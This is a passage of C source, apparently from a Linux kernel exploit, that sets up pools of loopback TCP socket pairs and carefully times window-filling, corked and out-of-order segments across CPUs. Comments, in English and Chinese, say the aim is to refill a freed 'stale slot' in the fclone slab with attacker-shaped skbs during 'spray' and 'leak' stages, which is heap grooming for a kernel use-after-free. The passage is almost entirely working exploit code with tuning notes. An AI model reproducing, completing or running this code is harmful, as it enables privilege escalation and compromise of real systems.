	unsigned int *mss;
	unsigned int *wnds;
	atomic_uint next_index;
	atomic_uint failures;
	int worker_cpu[DECOY_MAX_CPUS];
	unsigned int worker_ncpu;
};

struct decoy_prepare_worker_arg {
	struct decoy_prepare_worker_ctx *ctx;
	int listener;
	struct sockaddr_in address;
	unsigned int tid;
};

static void *decoy_prepare_worker(void *opaque)
{
	struct decoy_prepare_worker_arg *arg = opaque;
	struct decoy_prepare_worker_ctx *ctx = arg->ctx;
	int cpu = ctx->worker_cpu[arg->tid % ctx->worker_ncpu];

	if (cpu >= 0) {
		cpu_set_t set;

		CPU_ZERO(&set);
		CPU_SET(cpu, &set);
		(void)sched_setaffinity(0, sizeof(set), &set);
	}
	for (;;) {
		unsigned int idx = atomic_fetch_add_explicit(
			&ctx->next_index, 1U, memory_order_relaxed);
		unsigned int l_len = 0, mss = 0, wnd = 0;
		int err;

		if (idx >= ctx->want)
			break;
		err = decoy_make_pair(ctx->filter, arg->listener,
				      &arg->address, ctx->cursor,
				      &ctx->d->pairs[idx], &l_len, &mss,
				      &wnd);
		if (err != 0) {
			ctx->d->failed[idx] = 1;
			(void)atomic_fetch_add_explicit(&ctx->failures, 1U,
							memory_order_relaxed);
			continue;
		}
		ctx->d->llens[idx] = l_len;
		ctx->mss[idx] = mss;
		ctx->wnds[idx] = wnd;
		ctx->d->failed[idx] = 0;
	}
	return NULL;
}

static unsigned int decoy_prepare(struct decoy_set *d,
				  const struct sock_filter *filter,
				  int avoid_cpu)
{
	unsigned int per_cpu = DECOY_PER_CPU_DEFAULT;
	unsigned int want = DECOY_PAIRS_DEFAULT;
	unsigned int i;
	unsigned int min_mss = 0;
	unsigned int alias_seq;
	unsigned int nthreads;
	unsigned int created = 0;
	unsigned int failed = 0;
	unsigned int kept = 0;
	unsigned int *mss = NULL;
	struct decoy_port_cursor cursor;
	struct decoy_prepare_worker_ctx ctx;
	struct decoy_prepare_worker_arg args[DECOY_PREPARE_THREADS];
	pthread_t threads[DECOY_PREPARE_THREADS];
	int listeners[DECOY_PREPARE_THREADS];
	struct sockaddr_in addresses[DECOY_PREPARE_THREADS];

	/* A parked decoy pool from an earlier safe miss keeps its loopback
	 * ports bound in the keeper for the lifetime of the boot.  Rotate
	 * through 127.0.0.2..127.0.0.250 (deterministic per pid/process and
	 * slot) so a subsequent run can allocate its full 6144-pair pool
	 * without a reboot; decoy counts, CPU focus and ordering are
	 * unchanged. */
	alias_seq = atomic_fetch_add_explicit(&g_decoy_alias_seq, 1U,
					      memory_order_relaxed);
	memset(&cursor, 0, sizeof(cursor));
	atomic_init(&cursor.next, DECOY_PORT_BASE);
	cursor.addr = decoy_alias_addr(alias_seq);

	decoy_init(d);
	decoy_init_cpus(d);
	if (d->ncpu <= 0)
		return 0;
	{
		const char *e = getenv("DECOY_PAIRS");

		if (e != NULL && e[0] != '\0') {
			unsigned long v = strtoul(e, NULL, 0);

			if (v >= 1UL && v <= DECOY_MAX_PAIRS)
				want = (unsigned int)v;
		}
	}
	{
		const char *e = getenv("DECOY_PER_CPU");

		if (e != NULL && e[0] != '\0') {
			unsigned long v = strtoul(e, NULL, 0);

			if (v >= 1UL && v <= 1024UL) {
				per_cpu = (unsigned int)v;
				want = per_cpu * (unsigned int)d->ncpu;
			}
		}
	}
	if (want > DECOY_MAX_PAIRS)
		want = DECOY_MAX_PAIRS;
	if (want == 0)
		return 0;
	per_cpu = (want + (unsigned int)d->ncpu - 1U) /
		(unsigned int)d->ncpu;
	d->per_cpu = per_cpu;
	d->pairs = calloc(want, sizeof(*d->pairs));
	d->failed = calloc(want, 1);
	d->llens = calloc(want, sizeof(*d->llens));
	d->wnds = calloc(want, sizeof(*d->wnds));
	mss = calloc(want, sizeof(*mss));
	if (d->pairs == NULL || d->failed == NULL || d->llens == NULL ||
	    d->wnds == NULL || mss == NULL) {
		free(mss);
		decoy_free_arrays(d);
		return 0;
	}
	for (i = 0; i < want; i++) {
		d->pairs[i].tx = d->pairs[i].rx = -1;
		/* Mark every slot failed until a worker actually establishes
		 * its pair, so slots whose worker thread could not be created
		 * are never compacted in as live pairs. */
		d->failed[i] = 1;
	}

	memset(&ctx, 0, sizeof(ctx));
	ctx.d = d;
	ctx.filter = filter;
	ctx.cursor = &cursor;
	ctx.want = want;
	ctx.mss = mss;
	ctx.wnds = d->wnds;
	atomic_init(&ctx.next_index, 0);
	atomic_init(&ctx.failures, 0);
	for (i = 0; i < (unsigned int)d->ncpu; i++) {
		if (d->cpus[i] == avoid_cpu)
			continue;
		ctx.worker_cpu[ctx.worker_ncpu++] = d->cpus[i];
	}
	if (ctx.worker_ncpu == 0) {
		for (i = 0; i < (unsigned int)d->ncpu; i++)
			ctx.worker_cpu[ctx.worker_ncpu++] = d->cpus[i];
	}
	nthreads = want < DECOY_PREPARE_THREADS ? want :
		   DECOY_PREPARE_THREADS;
	if (nthreads == 0)
		nthreads = 1;

	/* One listener per worker keeps each pair's tx/rx strictly matched
	 * while still sharing the atomic port cursor. */
	for (i = 0; i < nthreads; i++) {
		listeners[i] = decoy_open_listener(&addresses[i], &cursor);
		if (listeners[i] < 0) {
			fprintf(stderr, "DECOY_LISTENER_FAIL errno=%d\n",
				-listeners[i]);
			for (unsigned int j = 0; j < i; j++)
				close(listeners[j]);
			free(mss);
			decoy_free_arrays(d);
			return 0;
		}
	}
	for (i = 0; i < nthreads; i++) {
		args[i].ctx = &ctx;
		args[i].listener = listeners[i];
		args[i].address = addresses[i];
		args[i].tid = i;
		threads[i] = 0;
		if (pthread_create(&threads[i], NULL, decoy_prepare_worker,
				   &args[i]) == 0)
			created++;
		else
			threads[i] = 0;
	}
	if (created == 0) {
		args[0].ctx = &ctx;
		args[0].listener = listeners[0];
		args[0].address = addresses[0];
		args[0].tid = 0;
		decoy_prepare_worker(&args[0]);
	} else {
		for (i = 0; i < nthreads; i++)
			if (threads[i] != 0)
				(void)pthread_join(threads[i], NULL);
	}
	for (i = 0; i < nthreads; i++)
		close(listeners[i]);

	failed = atomic_load_explicit(&ctx.failures, memory_order_relaxed);
	for (i = 0; i < want; i++) {
		if (d->failed[i]) {
			continue;
		}
		if (kept != i) {
			d->pairs[kept] = d->pairs[i];
			d->llens[kept] = d->llens[i];
			d->wnds[kept] = d->wnds[i];
			d->failed[kept] = 0;
		}
		if (d->l_len == 0)
			d->l_len = d->llens[kept];
		if (min_mss == 0 || mss[i] < min_mss)
			min_mss = mss[i];
		kept++;
	}
	d->count = kept;
	d->mss = min_mss;
	free(mss);
	if (failed != 0)
		fprintf(stderr, "DECOY_PREPARE_FAILED failed=%u kept=%u\n",
			failed, kept);
	if (d->count == 0) {
		decoy_free_arrays(d);
		return 0;
	}
	fprintf(stderr,
		"DECOY_GEOM pairs=%u cpus=%d mss=%u l_len=%u ports=%u-%u\n",
		d->count, d->ncpu, d->mss, d->l_len, DECOY_PORT_BASE,
		DECOY_PORT_END);
	return d->count;
}

#define DECOY_CHUNK_PAIRS 64U

static unsigned int decoy_wait_ooo(struct decoy_set *d);

struct decoy_ooo_arg {
	struct decoy_set *d;
	unsigned int first;
	unsigned int end;
	unsigned int total;
	unsigned int complete;
	unsigned int failed;
};

static void *decoy_ooo_scan_worker(void *opaque)
{
	struct decoy_ooo_arg *a = opaque;
	unsigned int i;

	for (i = a->first; i < a->end; i++) {
		unsigned int n = 0;

		if (a->d->failed != NULL && a->d->failed[i]) {
			a->failed++;
			continue;
		}
		if (read_ooo_packets(a->d->pairs[i].rx, &n) == 0) {
			a->total += n;
			if (n >= 1)
				a->complete++;
		}
	}
	return NULL;
}

/* One full OOO-tree scan is a getsockopt/ioctl per pair; split it over
 * the CPUs in our affinity mask so one poll pass costs a third. */
static void decoy_ooo_scan_parallel(struct decoy_set *d, unsigned int *total,
				    unsigned int *complete,
				    unsigned int *failed)
{
	struct decoy_ooo_arg args[DECOY_MAX_CPUS];
	pthread_t tids[DECOY_MAX_CPUS];
	cpu_set_t set;
	unsigned int ncpu = 0, k;
	unsigned int n = d->count;

	*total = 0;
	*complete = 0;
	*failed = 0;
	if (n == 0)
		return;
	CPU_ZERO(&set);
	if (sched_getaffinity(0, sizeof(set), &set) == 0) {
		for (k = 0; k < (unsigned int)CPU_SETSIZE &&
			    ncpu < (unsigned int)DECOY_MAX_CPUS; k++) {
			if (CPU_ISSET((int)k, &set))
				ncpu++;
		}
	}
	if (ncpu < 2U) {
		struct decoy_ooo_arg one;

		one.d = d;
		one.first = 0;
		one.end = n;
		one.total = 0;
		one.complete = 0;
		one.failed = 0;
		decoy_ooo_scan_worker(&one);
		*total = one.total;
		*complete = one.complete;
		*failed = one.failed;
		return;
	}
	for (k = 0; k < ncpu; k++) {
		args[k].d = d;
		args[k].first = (unsigned int)(((uint64_t)n * k) / ncpu);
		args[k].end = (unsigned int)(((uint64_t)n * (k + 1U)) / ncpu);
		args[k].total = 0;
		args[k].complete = 0;
		args[k].failed = 0;
		tids[k] = 0;
		if (pthread_create(&tids[k], NULL, decoy_ooo_scan_worker,
				   &args[k]) != 0) {
			tids[k] = 0;
			decoy_ooo_scan_worker(&args[k]);
		}
	}
	for (k = 0; k < ncpu; k++) {
		if (tids[k] != 0)
			(void)pthread_join(tids[k], NULL);
		*total += args[k].total;
		*complete += args[k].complete;
		*failed += args[k].failed;
	}
}

static unsigned int decoy_wait_ooo(struct decoy_set *d)
{
	unsigned int i, j;

	/* Wait until every non-failed receiver reports its B skb queued in
	 * the OOO rbtree. */
	{
		uint64_t deadline = deadline_after_ms(5000U);

		for (j = 0;; j++) {
			unsigned int complete = 0;
			unsigned int total = 0;
			unsigned int failed = 0;

			decoy_ooo_scan_parallel(d, &total, &complete,
						&failed);
			d->ooo = total;
			d->err_pairs = failed;
			if (complete + failed >= d->count) {
				d->incomplete_count = d->count - complete -
					failed;
				d->incomplete = (d->incomplete_count != 0);
				if (failed != 0)
					d->incomplete = true;
				break;
			}
			if (monotonic_ns() >= deadline || stopping()) {
				unsigned int complete2 = 0;
				unsigned int failed2 = 0;

				for (i = 0; i < d->count; i++) {
					unsigned int n = 0;

					if (d->failed != NULL &&
					    d->failed[i]) {
						failed2++;
						continue;
					}
					if (read_ooo_packets(
						    d->pairs[i].rx, &n) == 0 &&
					    n >= 1)
						complete2++;
				}
				d->incomplete_count = d->count - complete2 -
					failed2;
				if (failed2 != 0)
					d->incomplete = true;
				if (d->incomplete_count != 0)
					d->incomplete = true;
				break;
			}
			usleep(500);
		}
	}
	if (d->incomplete && getenv("DECOY_DEBUG") != NULL) {
		unsigned int shown = 0;

		for (i = 0; i < d->count && shown < 8U; i++) {
			struct tcp_info rxi, txi;
			socklen_t rl = sizeof(rxi), tl = sizeof(txi);
			unsigned int n = 0, rmem = 0, bl = 0;
			int fion = 0;

			if (d->failed != NULL && d->failed[i])
				continue;
			if (read_ooo_packets(d->pairs[i].rx, &n) != 0 || n != 0)
				continue;
			memset(&rxi, 0, sizeof(rxi));
			memset(&txi, 0, sizeof(txi));
			(void)getsockopt(d->pairs[i].rx, IPPROTO_TCP, TCP_INFO,
					 &rxi, &rl);
			(void)getsockopt(d->pairs[i].tx, IPPROTO_TCP, TCP_INFO,
					 &txi, &tl);
			(void)ioctl(d->pairs[i].rx, FIONREAD, &fion);
			(void)read_socket_meminfo(d->pairs[i].rx, &rmem, &bl);
			fprintf(stderr,
				"DECOY_MISS i=%u rx_state=%u rx_ooo=%u rx_rmem=%u rx_bl=%u rx_fion=%d tx_state=%u tx_unacked=%u tx_retrans=%u tx_wnd=%u notsent=%u cwnd=%u ssthresh=%u mss=%u\n",
				i, rxi.tcpi_state, n, rmem, bl, fion,
				txi.tcpi_state, txi.tcpi_unacked,
				txi.tcpi_total_retrans, txi.tcpi_snd_wnd,
				txi.tcpi_notsent_bytes, txi.tcpi_snd_cwnd,
				txi.tcpi_snd_ssthresh, txi.tcpi_snd_mss);
			shown++;
		}
	}
	return d->sent;
}

/* Window-hold decoy arm for Stage B/C.
 *
 * L's fclone object must be allocated while the stale slot is still
 * occupied by post-gate guards, i.e. before the guard drain.  Sending L
 * early normally lets the 200 ms RTO collapse cwnd to 1 before the later
 * B send; holding L with TCP_CORK alone is not enough because the TCP
 * zero-window probe timer flushes a corked partial segment after ~200 ms.
 * To keep L unsent and RTO-free for the whole guard phase, each receiver
 * is first filled to a zero advertised window with in-order 'D' filler
 * (SO_RCVBUF=2048; one 2000-byte send fills it), then L (one byte short
 * of MSS) is queued with TCP_CORK.  With snd_wnd=0 the probe timer only
 * emits zero-window probes and never advances L or starts its RTO.
 *
 * decoy_fire_b() drains the filler to reopen the window, waits for
 * the window update, and then uncorks L and sends B back-to-back on the
 * focus CPU.
 */
/* Arm phase 1: push the full measured receive window of in-order 'D'
 * filler on every decoy pair, pinned to CPUs other than q_cpu.  Sending
 * exactly the advertised window in one call lets the receiver close its
 * window without leaving unsent D bytes ahead of L; decoy_arm_l_wait()
 * verifies that state (and tops up only if the advertised window moved)
 * before queuing L. */
struct decoy_arm_ctx {
	struct decoy_set *d;
	unsigned char *fill;
	unsigned char *lost;
	unsigned int nallowed;
	unsigned int slice;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int armed;
	unsigned int timeout_count;
	unsigned int bad_state;
};

/* Per-CPU slice of the "fill the receive window with D" phase.  Pinning
 * only has to stay off q_cpu; the old code ran every slice one after the
 * other on the calling thread. */
static void decoy_arm_send_slice(struct decoy_arm_ctx *ctx)
{
	struct decoy_set *d = ctx->d;
	unsigned int i;

	if (pin_current_thread((int)ctx->allowed[ctx->slice]) != 0) {
		for (i = ctx->slice; i < d->count; i += ctx->nallowed)
			if (d->failed != NULL)
				d->failed[i] = 1;
		return;
	}
	for (i = ctx->slice; i < d->count; i += ctx->nallowed) {
		if (d->failed != NULL && d->failed[i])
			continue;
		if (d->wnds[i] == 0U ||
		    send_once(d->pairs[i].tx, ctx->fill,
			      (size_t)d->wnds[i]) != 0) {
			if (d->failed != NULL)
				d->failed[i] = 1;
			continue;
		}
		ctx->armed++;
	}
}

static void *decoy_arm_send_worker(void *opaque)
{
	decoy_arm_send_slice(opaque);
	return NULL;
}

/* Per-CPU slice of the settle/L-queue phase: fills the rest of the
 * advertised window, corks and queues the sub-MSS L gap on pairs
 * [lo,hi).  All pairs are independent, so the slices run in parallel;
 * the per-slice state that used to be a single shared scan is kept in
 * the slice context. */
static void decoy_arm_wait_slice(struct decoy_arm_ctx *ctx)
{
	struct decoy_set *d = ctx->d;
	unsigned int lo, hi, i;
	unsigned int remaining;
	unsigned char *done = NULL;
	uint64_t deadline;

	lo = (unsigned int)(((uint64_t)d->count * ctx->slice) /
			    (uint64_t)ctx->nallowed);
	hi = (unsigned int)(((uint64_t)d->count * (ctx->slice + 1U)) /
			    (uint64_t)ctx->nallowed);
	if (lo >= hi)
		return;
	if (pin_current_thread((int)ctx->allowed[ctx->slice]) != 0) {
		for (i = lo; i < hi; i++)
			if (d->failed != NULL)
				d->failed[i] = 1;
		ctx->bad_state++;
		return;
	}
	done = calloc(d->count, 1);
	if (done == NULL) {
		for (i = lo; i < hi; i++)
			if (d->failed != NULL)
				d->failed[i] = 1;
		ctx->bad_state++;
		return;
	}
	remaining = 0;
	for (i = lo; i < hi; i++) {
		if (d->failed != NULL && d->failed[i])
			done[i] = 1;
		else
			remaining++;
	}
	deadline = deadline_after_ms(3000U);
	while (remaining != 0U && !stopping() &&
	       monotonic_ns() < deadline) {
		unsigned int progress = 0;

		for (i = lo; i < hi; i++) {
			struct tcp_info info;
			socklen_t size = sizeof(info);
			unsigned int chunk;

			if (done[i])
				continue;
			memset(&info, 0, sizeof(info));
			if (getsockopt(d->pairs[i].tx, IPPROTO_TCP, TCP_INFO,
				       &info, &size) != 0) {
				ctx->bad_state++;
				if (d->failed != NULL)
					d->failed[i] = 1;
				done[i] = 1;
				remaining--;
				continue;
			}
			/* QUICKACK only flushes an ACK that is already
			 * scheduled: setting it before the D send was a
			 * no-op.  Re-arm it while the peer still owes us
			 * an ACK (unacked != 0) so the delayed-ACK timer
			 * does not hold the zero-window update for ~40ms. */
			if (info.tcpi_unacked != 0U && d->pairs[i].rx >= 0)
				(void)set_integer_option(d->pairs[i].rx,
					IPPROTO_TCP, TCP_QUICKACK, 1);
			if (info.tcpi_snd_wnd == 0U) {
				if (info.tcpi_unacked != 0U) {
					progress = 1;
					continue;
				}
				if (info.tcpi_notsent_bytes != 0U) {
					/* Unsent D ahead of L at a closed
					 * window cannot be repaired without
					 * draining the receiver. */
					ctx->timeout_count++;
					if (d->failed != NULL)
						d->failed[i] = 1;
					done[i] = 1;
					remaining--;
					continue;
				}
				if (set_integer_option(d->pairs[i].tx,
						       IPPROTO_TCP,
						       TCP_CORK, 1) != 0 ||
				    send_once_eor(d->pairs[i].tx, ctx->lost,
						  (size_t)d->llens[i] - 1U) != 0) {
					ctx->bad_state++;
					if (d->failed != NULL)
						d->failed[i] = 1;
					done[i] = 1;
					remaining--;
					continue;
				}
				memset(&info, 0, sizeof(info));
				if (getsockopt(d->pairs[i].tx, IPPROTO_TCP,
					       TCP_INFO, &info, &size) != 0 ||
				    info.tcpi_snd_wnd != 0U ||
				    info.tcpi_unacked != 0U ||
				    info.tcpi_notsent_bytes !=
					    (int32_t)(d->llens[i] - 1U)) {
					ctx->bad_state++;
					if (d->failed != NULL)
						d->failed[i] = 1;
				} else {
					ctx->armed++;
				}
				done[i] = 1;
				remaining--;
				progress = 1;
				continue;
			}
			if (info.tcpi_unacked != 0U ||
			    info.tcpi_notsent_bytes != 0U) {
				progress = 1;
				continue;
			}
			chunk = info.tcpi_snd_wnd < d->llens[i] ?
				info.tcpi_snd_wnd : d->llens[i];
			if (chunk == 0U ||
			    send_once(d->pairs[i].tx, ctx->fill,
				      (size_t)chunk) != 0) {
				ctx->bad_state++;
				if (d->failed != NULL)
					d->failed[i] = 1;
				done[i] = 1;
				remaining--;
				continue;
			}
			progress = 1;
		}
		if (remaining == 0U)
			break;
		if (!progress) {
			if (monotonic_ns() >= deadline || stopping())
				break;
			usleep(1000);
		}
	}
	for (i = lo; i < hi; i++) {
		if (done[i])
			continue;
		ctx->timeout_count++;
		if (d->failed != NULL)
			d->failed[i] = 1;
	}
	free(done);
}

static void *decoy_arm_wait_worker(void *opaque)
{
	decoy_arm_wait_slice(opaque);
	return NULL;
}

static unsigned int decoy_arm_l_send(struct decoy_set *d, int exclude_cpu)
{
	unsigned char *fill = NULL;
	unsigned int max_wnd = 0;
	unsigned int k, i;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int nallowed = 0;
	int orig_cpu;
	unsigned int armed = 0;
	struct decoy_arm_ctx ctx[DECOY_MAX_CPUS];
	pthread_t tids[DECOY_MAX_CPUS];

	if (d == NULL || d->pairs == NULL || d->llens == NULL ||
	    d->wnds == NULL || d->count == 0 || d->ncpu <= 0)
		return 0;
	for (i = 0; i < d->count; i++) {
		if (d->failed != NULL && d->failed[i])
			continue;
		if (d->wnds[i] > max_wnd)
			max_wnd = d->wnds[i];
	}
	if (max_wnd == 0U)
		return 0;
	fill = malloc(max_wnd);
	if (fill == NULL)
		return 0;
	memset(fill, 'D', max_wnd);
	for (k = 0; k < (unsigned int)d->ncpu; k++)
		if (d->cpus[k] != exclude_cpu)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	if (nallowed == 0)
		for (k = 0; k < (unsigned int)d->ncpu; k++)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	orig_cpu = sched_getcpu();
	for (k = 0; k < nallowed; k++) {
		ctx[k].d = d;
		ctx[k].fill = fill;
		ctx[k].lost = NULL;
		ctx[k].nallowed = nallowed;
		ctx[k].slice = k;
		memcpy(ctx[k].allowed, allowed, sizeof(allowed));
		ctx[k].armed = 0;
		ctx[k].timeout_count = 0;
		ctx[k].bad_state = 0;
		tids[k] = 0;
		if (pthread_create(&tids[k], NULL, decoy_arm_send_worker,
				   &ctx[k]) != 0) {
			tids[k] = 0;
			decoy_arm_send_slice(&ctx[k]);
			if (orig_cpu >= 0)
				(void)pin_current_thread(orig_cpu);
		}
	}
	for (k = 0; k < nallowed; k++) {
		if (tids[k] != 0)
			(void)pthread_join(tids[k], NULL);
		armed += ctx[k].armed;
	}
	free(fill);
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
	d->sent = armed;
	return armed;
}

static unsigned int decoy_arm_l_wait(struct decoy_set *d, int exclude_cpu)
{
	unsigned char *fill = NULL;
	unsigned char *lost = NULL;
	unsigned int max_l = 0;
	unsigned int k, i;
	unsigned int allowed[DECOY_MAX_CPUS];
	unsigned int nallowed = 0;
	int orig_cpu;
	unsigned int armed = 0;
	unsigned int timeout_count = 0;
	unsigned int bad_state = 0;
	struct decoy_arm_ctx ctx[DECOY_MAX_CPUS];
	pthread_t tids[DECOY_MAX_CPUS];

	if (d == NULL || d->pairs == NULL || d->llens == NULL ||
	    d->wnds == NULL || d->count == 0 || d->ncpu <= 0)
		return 0;
	for (i = 0; i < d->count; i++)
		if (d->llens[i] > max_l)
			max_l = d->llens[i];
	if (max_l < 2U)
		return 0;
	fill = malloc(max_l);
	lost = malloc(max_l);
	if (fill == NULL || lost == NULL) {
		free(fill);
		free(lost);
		if (d->failed != NULL)
			for (i = 0; i < d->count; i++)
				d->failed[i] = 1;
		return 0;
	}
	memset(fill, 'D', max_l);
	memset(lost, 'L', max_l);
	for (k = 0; k < (unsigned int)d->ncpu; k++)
		if (d->cpus[k] != exclude_cpu)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	if (nallowed == 0)
		for (k = 0; k < (unsigned int)d->ncpu; k++)
			allowed[nallowed++] = (unsigned int)d->cpus[k];
	orig_cpu = sched_getcpu();
	for (k = 0; k < nallowed; k++) {
		ctx[k].d = d;
		ctx[k].fill = fill;
		ctx[k].lost = lost;
		ctx[k].nallowed = nallowed;
		ctx[k].slice = k;
		memcpy(ctx[k].allowed, allowed, sizeof(allowed));
		ctx[k].armed = 0;
		ctx[k].timeout_count = 0;
		ctx[k].bad_state = 0;
		tids[k] = 0;
		if (pthread_create(&tids[k], NULL, decoy_arm_wait_worker,
				   &ctx[k]) != 0) {
			tids[k] = 0;
			decoy_arm_wait_slice(&ctx[k]);
			if (orig_cpu >= 0)
				(void)pin_current_thread(orig_cpu);
		}
	}
	for (k = 0; k < nallowed; k++) {
		if (tids[k] != 0)
			(void)pthread_join(tids[k], NULL);
		armed += ctx[k].armed;
		timeout_count += ctx[k].timeout_count;
		bad_state += ctx[k].bad_state;
	}
	free(fill);
	free(lost);
	if (timeout_count != 0U || bad_state != 0U)
		fprintf(stderr,
			"DECOY_ARM_WAIT_FAIL timeout=%u bad_state=%u armed=%u/%u\n",
			timeout_count, bad_state, armed, d->count);
	if (orig_cpu >= 0)
		(void)pin_current_thread(orig_cpu);
	d->sent = armed;
	return armed;
}

/* Combined arm helper: fill the receive window with D and queue the
 * corked sub-MSS L gap.  Called before close(old_fd)/close(q_fd) and
 * before the guard drain so every D/L allocation happens while the stale
 * slot is still live. */
/* 1.91: D 填充发完后，decoy_arm_l_wait 要等对端把 D 全 ACK 掉
 * （tcpi_unacked==0）并且通告零窗口，才能给 L 上 cork。对端默认走延迟
 * ACK（40ms 定时器），实测三个阶段稳定多等 47.4/47.4/50.7ms，与对数、
 * CPU 都无关——纯等定时器。tx 与 rx 都是本进程的 socket（tx 发、对端 rx
 * 收），所以直接在接收侧 rx 上打开 TCP_QUICKACK，让 D 到达时立刻回 ACK。
 * DECOY_QUICKACK=0 可回退。 */
static void decoy_arm_quickack(struct decoy_set *d)
{
	unsigned int k;
	const char *e = getenv("DECOY_QUICKACK");

	if (e != NULL && e[0] == '0')
		return;
	if (d == NULL || d->pairs == NULL)
		return;
	for (k = 0; k < d->count; k++) {
		if (d->failed != NULL && d->failed[k])
			continue;
		if (d->pairs[k].rx >= 0)
			(void)set_integer_option(d->pairs[k].rx,
				IPPROTO_TCP, TCP_QUICKACK, 1);
	}
}

static unsigned int decoy_arm_l(struct decoy_set *d, int exclude_cpu)
{
	uint64_t t0 = monotonic_ns();
	unsigned int sent;
	uint64_t t1 = monotonic_ns();
	unsigned int armed;

	decoy_arm_quickack(d);
	sent = decoy_arm_l_send(d, exclude_cpu);
	t1 = monotonic_ns();
	armed = decoy_arm_l_wait(d, exclude_cpu);

	if (getenv("DECOY_TIMING"))
		fprintf(stderr, "DECOYTIME arm count=%u send_ms=%llu wait_ms=%llu\n",
			d ? d->count : 0,
			(unsigned long long)((t1 - t0) / 1000000ULL),
			(unsigned long long)((monotonic_ns() - t1) / 1000000ULL));
	/* Always report the send/wait split so a stalled phase is visible. */
	fprintf(stderr, "DECOY_ARM_SPLIT send_us=%llu wait_us=%llu\n",
		(unsigned long long)((t1 - t0) / 1000ULL),
		(unsigned long long)((monotonic_ns() - t1) / 1000ULL));
	return sent < armed ? sent : armed;
}

static void decoy_alloc_b_slice(struct decoy_set *d,
				const unsigned char *behind,
				unsigned int first, unsigned int end, int cpu)
{
	unsigned int i;

	if (first >= end)
		return;
	if (sched_getcpu() != cpu && pin_current_thread(cpu) != 0) {
		if (d->failed != NULL)
			for (i = first; i < end; i++)
				d->failed[i] = 1;
		return;
	}
	for (i = first; i < end; i++) {
		struct tcp_info info;
		socklen_t size = sizeof(info);
		int32_t want;

		if (d->failed != NULL && d->failed[i])
			continue;
		if (set_integer_option(d->pairs[i].tx, IPPROTO_TCP,
				       TCP_CORK, 1) != 0 ||
		    send_once(d->pairs[i].tx, behind,
			      (size_t)FULL_LEAK_AUX_B_SIZE) != 0) {
			if (d->failed != NULL)
				d->failed[i] = 1;
			continue;
		}
		want = (int32_t)(d->llens[i] - 1U) +
		       (int32_t)FULL_LEAK_AUX_B_SIZE;
		memset(&info, 0, sizeof(info));
		if (getsockopt(d->pairs[i].tx, IPPROTO_TCP, TCP_INFO,
			       &info, &size) != 0 ||
		    info.tcpi_snd_wnd != 0U ||
		    info.tcpi_unacked != 0U ||
		    info.tcpi_notsent_bytes != want) {
			if (d->failed != NULL)
				d->failed[i] = 1;
			continue;
		}
	}
}

/* Allocate the corked B skbs for pairs [first, end) on @cpu without
 * sending them yet.  Used by the Stage B/C root path to sweep old_cpu's
 * per-CPU fclone partial list immediately after the victim root is
 * detected (before the slower q_cpu guard/spray phase), so a stale slot
 * parked on old_cpu's cpu_partial list by the cross-CPU child-purge free
 * is filled with a valid OOO decoy skb instead of a SLUB freelist
 * pointer. */
static void decoy_alloc_b_range(struct decoy_set *d, unsigned int first,
				unsigned int end, int cpu)
{
	unsigned char behind[FULL_LEAK_AUX_B_SIZE];

	if (d == NULL || d->pairs == NULL || d->count == 0 ||
	    first >= end || first >= d->count)
		return;
	if (end > d->count)
		end = d->count;
	memset(behind, 'B', sizeof(behind));
	decoy_alloc_b_slice(d, behind, first, end, cpu);
}

/* @already_allocated leading pairs have had their corked B skb allocated
 * by an earlier decoy_alloc_b_range() call (on old_cpu).  Allocate the
 * remaining B skbs here, keeping most of them on focus_cpu for the
 * primary reclaim path and spreading a small safety slice over the other
 * CPUs, then run the common phase 2 uncork/deliver sequence for every
 * pair. */
/* Phase 2a: reopen the receiver window (drain D, wait for the window
 * update) per pair.  Chunks used to be walked by one thread round-robin
 * over the non-focus CPUs; the pairs are independent so run one slice
 * per non-focus CPU instead. */
struct decoy_reopen_arg {
	struct decoy_set *d;
	unsigned int first;
	unsigned int end;
	int cpu;
	unsigned char *drain_buf;
};

static void decoy_reopen_range(struct decoy_set *d, unsigned int first,
			       unsigned int end, int cpu,
			       unsigned char *drain_buf)
{
	unsigned int idx;

	if (first >= end)
		return;
	if (sched_getcpu() != cpu && pin_current_thread(cpu) != 0) {
		for (idx = first; idx < end; idx++)
			if (d->failed != NULL)
				d->failed[idx] = 1;
		return;
	}
	/* 1.96: 1.95 试过「先把整片 rx 的 D 全读完、再统一轮询」的两趟流水化，
	 * 实测反而更慢（reopen_us 17811/22324/18238/19034，1.94 逐对串行是
	 * 14929/14566/12831/15175）：窗口更新 ACK 确实是逐对到，但把 341 对的
	 * 判据放进一个统一轮询循环后，每趟要扫 341 次 getsockopt，轮空的那一趟
	 * 比原来「一对一等那一下」更贵。回退成逐对「抽干→轮询→下一个」。
	 * （1.94 还试过在这之前重打 TCP_QUICKACK，也没用，一并去掉。） */
	for (idx = first; idx < end; idx++) {
		unsigned int needed = d->llens[idx] + OOO_LEN;
		uint64_t deadline;

		if (d->failed != NULL && d->failed[idx])
			continue;
		for (;;) {
			ssize_t r = recv(d->pairs[idx].rx, drain_buf, 8192U,
					 MSG_DONTWAIT);
			if (r > 0)
				continue;
			if (r < 0 && errno == EINTR)
				continue;
			break;
		}
		deadline = deadline_after_ms(200U);
		for (;;) {
			struct tcp_info info;
			socklen_t size = sizeof(info);

			memset(&info, 0, sizeof(info));
			if (getsockopt(d->pairs[idx].tx, IPPROTO_TCP,
				       TCP_INFO, &info, &size) == 0 &&
			    info.tcpi_snd_wnd >= needed &&
			    info.tcpi_unacked == 1U &&
			    info.tcpi_notsent_bytes ==
				    (int32_t)FULL_LEAK_AUX_B_SIZE)
				break;
			if (monotonic_ns() >= deadline) {
				if (d->failed != NULL)
					d->failed[idx] = 1;
				break;
			}
			sched_yield();
		}
	}
}

static void *decoy_reopen_worker(void *opaque)
{
	struct decoy_reopen_arg *a = opaque;

	decoy_reopen_range(a->d, a->first, a->end, a->cpu, a->drain_buf);
	return NULL;
}

static void decoy_reopen_parallel(struct decoy_set *d,
				  const unsigned int *allowed,
				  unsigned int nallowed,
				  unsigned char *drain_buf)
{
	struct decoy_reopen_arg args[DECOY_MAX_CPUS];
	pthread_t tids[DECOY_MAX_CPUS];
	unsigned int k, nthreads = nallowed;

	if (d->count == 0 || nallowed == 0)
		return;
	if (nthreads > DECOY_MAX_CPUS)
